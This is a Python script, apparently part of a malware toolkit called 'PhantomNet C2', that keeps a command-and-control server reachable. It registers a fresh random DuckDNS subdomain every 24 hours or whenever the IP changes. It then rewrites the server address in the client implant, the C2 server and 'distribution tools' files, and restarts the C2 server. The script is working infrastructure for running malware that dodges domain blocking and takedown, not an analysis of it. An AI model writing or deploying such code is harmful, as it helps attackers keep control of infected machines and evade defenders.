#!/usr/bin/env python3
"""
PhantomNet C2 - DuckDNS Updater
Automatically updates IP address and DNS subdomain every 24 hours
"""

import requests
import time
import json
import os
import logging
import subprocess
import random
import string
from datetime import datetime, timedelta
from threading import Thread

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('duckdns.log'),
        logging.StreamHandler()
    ]
)

class DuckDNSUpdater:
    def __init__(self, token, base_domain="duckdns.org"):
        self.token = token
        self.base_domain = base_domain
        self.current_subdomain = None
        self.current_ip = None
        self.update_interval = 24 * 60 * 60  # 24 hours in seconds
        self.running = False
        
        # Load current configuration
        self.load_config()
    
    def load_config(self):
        """Load current configuration from file"""
        try:
            if os.path.exists('duckdns_config.json'):
                with open('duckdns_config.json', 'r') as f:
                    config = json.load(f)
                    self.current_subdomain = config.get('subdomain')
                    self.current_ip = config.get('ip')
                    logging.info(f"Loaded configuration: {self.current_subdomain}.{self.base_domain}")
        except Exception as e:
            logging.error(f"Error loading configuration: {e}")
    
    def save_config(self):
        """Save current configuration to file"""
        try:
            config = {
                'subdomain': self.current_subdomain,
                'ip': self.current_ip,
                'last_update': datetime.now().isoformat()
            }
            with open('duckdns_config.json', 'w') as f:
                json.dump(config, f, indent=2)
        except Exception as e:
            logging.error(f"Error saving configuration: {e}")
    
    def get_current_ip(self):
        """Get current public IP address"""
        try:
            # Try multiple IP check services
            ip_services = [
                'https://api.ipify.org',
                'https://ipinfo.io/ip',
                'https://icanhazip.com',
                'https://ident.me'
            ]
            
            for service in ip_services:
                try:
                    response = requests.get(service, timeout=10)
                    if response.status_code == 200:
                        ip = response.text.strip()
                        if self.is_valid_ip(ip):
                            return ip
                except:
                    continue
            
            logging.error("Could not get current IP address")
            return None
        except Exception as e:
            logging.error(f"Error getting current IP: {e}")
            return None
    
    def is_valid_ip(self, ip):
        """Validate IP address format"""
        try:
            parts = ip.split('.')
            if len(parts) != 4:
                return False
            for part in parts:
                if not 0 <= int(part) <= 255:
                    return False
            return True
        except:
            return False
    
    def generate_subdomain(self):
        """Generate a random subdomain name"""
        # Generate a random subdomain with phantom prefix
        prefix = "phantom"
        random_part = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))
        return f"{prefix}{random_part}"
    
    def update_dns(self, subdomain, ip):
        """Update DuckDNS with new subdomain and IP"""
        try:
            url = f"https://www.duckdns.org/update"
            params = {
                'domains': subdomain,
                'token': self.token,
                'ip': ip
            }
            
            response = requests.get(url, params=params, timeout=30)
            
            if response.status_code == 200:
                if response.text.strip() == 'OK':
                    logging.info(f"Successfully updated DNS: {subdomain}.{self.base_domain} -> {ip}")
                    return True
                else:
                    logging.error(f"DuckDNS update failed: {response.text}")
                    return False
            else:
                logging.error(f"DuckDNS update failed with status code: {response.status_code}")
                return False
                
        except Exception as e:
            logging.error(f"Error updating DNS: {e}")
            return False
    
    def update_server_config(self, new_domain):
        """Update server configuration files with new domain"""
        try:
            # Update client configuration
            client_files = ['phantom_client.py', 'client.py']
            for filename in client_files:
                if os.path.exists(filename):
                    with open(filename, 'r') as f:
                        content = f.read()
                    
                    # Update SERVER_URL
                    import re
                    old_url_pattern = r'SERVER_URL\s*=\s*["\'][^"\']*["\']'
                    new_url = f'SERVER_URL = "https://{new_domain}:8443"'
                    content = re.sub(old_url_pattern, new_url, content)
                    
                    with open(filename, 'w') as f:
                        f.write(content)
                    
                    logging.info(f"Updated {filename} with new domain: {new_domain}")
            
            # Update server configuration
            server_files = ['phantom_c2_server.py', 'c2_server.py']
            for filename in server_files:
                if os.path.exists(filename):
                    with open(filename, 'r') as f:
                        content = f.read()
                    
                    # Update any hardcoded domains
                    old_domain_pattern = r'your-c2-server\.com'
                    content = content.replace('your-c2-server.com', new_domain)
                    
                    with open(filename, 'w') as f:
                        f.write(content)
                    
                    logging.info(f"Updated {filename} with new domain: {new_domain}")
            
            # Update distribution tools configuration
            if os.path.exists('distribution_tools.py'):
                with open('distribution_tools.py', 'r') as f:
                    content = f.read()
                
                old_domain_pattern = r'phantom\.yourdomain\.com'
                content = content.replace('phantom.yourdomain.com', new_domain)
                
                with open('distribution_tools.py', 'w') as f:
                    f.write(content)
                
                logging.info(f"Updated distribution_tools.py with new domain: {new_domain}")
                
        except Exception as e:
            logging.error(f"Error updating server configuration: {e}")
    
    def restart_services(self):
        """Restart C2 server and related services"""
        try:
            logging.info("Restarting C2 server services...")
            
            # Kill existing processes
            subprocess.run(['pkill', '-f', 'phantom_c2_server.py'], 
                         capture_output=True, text=True)
            subprocess.run(['pkill', '-f', 'c2_server.py'], 
                         capture_output=True, text=True)
            
            # Wait a moment
            time.sleep(2)
            
            # Start new server process
            subprocess.Popen(['python3', 'phantom_c2_server.py'], 
                           stdout=subprocess.DEVNULL, 
                           stderr=subprocess.DEVNULL)
            
            logging.info("C2 server restarted successfully")
            
        except Exception as e:
            logging.error(f"Error restarting services: {e}")
    
    def should_update(self):
        """Check if it's time to update"""
        try:
            if not self.current_ip or not self.current_subdomain:
                return True
            
            # Check if IP has changed
            current_ip = self.get_current_ip()
            if current_ip and current_ip != self.current_ip:
                logging.info(f"IP address changed: {self.current_ip} -> {current_ip}")
                return True
            
            # Check if 24 hours have passed
            if os.path.exists('duckdns_config.json'):
                with open('duckdns_config.json', 'r') as f:
                    config = json.load(f)
                    last_update = datetime.fromisoformat(config.get('last_update', '1970-01-01T00:00:00'))
                    if datetime.now() - last_update > timedelta(hours=24):
                        logging.info("24 hours passed, updating DNS")
                        return True
            
            return False
            
        except Exception as e:
            logging.error(f"Error checking if update is needed: {e}")
            return True
    
    def perform_update(self):
        """Perform the DNS update"""
        try:
            # Get current IP
            current_ip = self.get_current_ip()
            if not current_ip:
                logging.error("Could not get current IP address")
                return False
            
            # Generate new subdomain
            new_subdomain = self.generate_subdomain()
            
            # Update DNS
            if self.update_dns(new_subdomain, current_ip):
                # Update configuration
                self.current_subdomain = new_subdomain
                self.current_ip = current_ip
                self.save_config()
                
                # Update server configuration
                new_domain = f"{new_subdomain}.{self.base_domain}"
                self.update_server_config(new_domain)
                
                # Restart services
                self.restart_services()
                
                logging.info(f"DNS update completed successfully: {new_domain}")
                return True
            else:
                logging.error("DNS update failed")
                return False
                
        except Exception as e:
            logging.error(f"Error performing update: {e}")
            return False
    
    def run(self):
        """Main update loop"""
        self.running = True
        logging.info("DuckDNS updater started")
        
        while self.running:
            try:
                if self.should_update():
                    self.perform_update()
                
                # Sleep for 1 hour before checking again
                time.sleep(60 * 60)
                
            except KeyboardInterrupt:
                logging.info("DuckDNS updater stopped by user")
                self.running = False
            except Exception as e:
                logging.error(f"Error in update loop: {e}")
                time.sleep(60 * 60)  # Wait an hour before retrying
    
    def stop(self):
        """Stop the updater"""
        self.running = False

def main():
    """Main entry point"""
    # Get DuckDNS token from environment or config
    token = os.getenv('DUCKDNS_TOKEN')
    
    if not token:
        # Try to load from config file
        try:
            if os.path.exists('duckdns_token.txt'):
                with open('duckdns_token.txt', 'r') as f:
                    token = f.read().strip()
        except:
            pass
    
    if not token:
        print("Error: DuckDNS token not found!")
        print("Please set DUCKDNS_TOKEN environment variable or create duckdns_token.txt file")
        return
    
    # Create and run updater
    updater = DuckDNSUpdater(token)
    updater.run()

if __name__ == "__main__":
    main()
